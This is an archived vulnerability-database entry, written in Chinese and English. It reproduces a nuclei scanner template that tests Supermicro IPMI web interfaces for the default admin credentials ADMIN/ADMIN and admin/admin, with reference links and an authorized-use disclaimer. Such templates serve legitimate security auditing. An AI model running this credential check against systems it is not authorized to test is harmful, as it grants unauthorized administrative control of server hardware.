---
title: 'supermicro-default-login: Supermicro Ipmi - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Supermicro Ipmi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/supermicro/supermicro-default-login.yaml
biupoc_url: https://poc.biu.life/ti/8v5C6fkxJhYdG7p8fZEoVtYK14Pf2e4C8smcfI4-pVfgj1TKF-ZSm5eHaUofY3G-XvhIJFK5GVxyZsVENeABKcim4dqZDiH0ln8
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/supermicro/supermicro-default-login.yaml
- https://www.supermicro.com/en/support/BMC_Unique_Password
- https://www.supermicro.com/support/BMC_Unique_Password_Guide.pdf
- https://gainanov.pro/eng-blog/sysad/supermicro-ipmi-default-password/
- https://ericmathison.com/blog/reset-supermicro-ipmi-password-to-factory-default
- https://strugglers.net/posts/2015/disabling-the-default-ipmi-credentials-on-a-supermicro-server/
- https://bobcares.com/blog/supermicro-reset-ipmi-password/
- https://1gbits.com/blog/resetting-the-supermicro-ipmi-default-password/
- https://quickpacket.com/billing/knowledgebase/20/Supermicro-Server-Remote-Access-via-IPMItool.html
- https://www.reddit.com/r/unRAID/comments/o8slfv/supermicro_ipmi_default_login_not_possible/
---

# supermicro-default-login: Supermicro Ipmi - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8v5C6fkxJhYdG7p8fZEoVtYK14Pf2e4C8smcfI4-pVfgj1TKF-ZSm5eHaUofY3G-XvhIJFK5GVxyZsVENeABKcim4dqZDiH0ln8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Supermicro Ipmi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Supermicro Ipmi default admin login credentials were successful.

## PoC

```yaml
id: supermicro-default-login

info:
  name: Supermicro Ipmi - Default Admin Login
  author: For3stCo1d
  severity: high
  description: Supermicro Ipmi default admin login credentials were successful.
  reference:
    - https://www.gearprimer.com/wiki/supermicro-ipmi-default-username-pasword/
  metadata:
    max-request: 2
  tags: supermicro,default-login,vuln

http:
  - raw:
      - |
        POST /cgi/login.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        name={{user}}&pwd={{pass}}

    attack: pitchfork
    payloads:
      user:
        - ADMIN
        - admin
      pass:
        - ADMIN
        - admin
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'self.location='
          - '/cgi/url_redirect.cgi?url_name=mainmenu'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206176ee8953ff776cebf5e9b6ab879508947d2011bdb43a66189d0813bc096518022100b220c6f72b6bb6274b9d081863d0e21465384568d20c34c2aa78b04b0f35c612:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_supermicro-default-login-supermicro-ipmi-default-admin-login.yaml`](../../pocs/2025/2025_supermicro-default-login-supermicro-ipmi-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/supermicro/supermicro-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/supermicro/supermicro-default-login.yaml
- https://www.supermicro.com/en/support/BMC_Unique_Password
- https://www.supermicro.com/support/BMC_Unique_Password_Guide.pdf
- https://gainanov.pro/eng-blog/sysad/supermicro-ipmi-default-password/
- https://ericmathison.com/blog/reset-supermicro-ipmi-password-to-factory-default
- https://strugglers.net/posts/2015/disabling-the-default-ipmi-credentials-on-a-supermicro-server/
- https://bobcares.com/blog/supermicro-reset-ipmi-password/
- https://1gbits.com/blog/resetting-the-supermicro-ipmi-default-password/
- https://quickpacket.com/billing/knowledgebase/20/Supermicro-Server-Remote-Access-via-IPMItool.html
- https://www.reddit.com/r/unRAID/comments/o8slfv/supermicro_ipmi_default_login_not_possible/
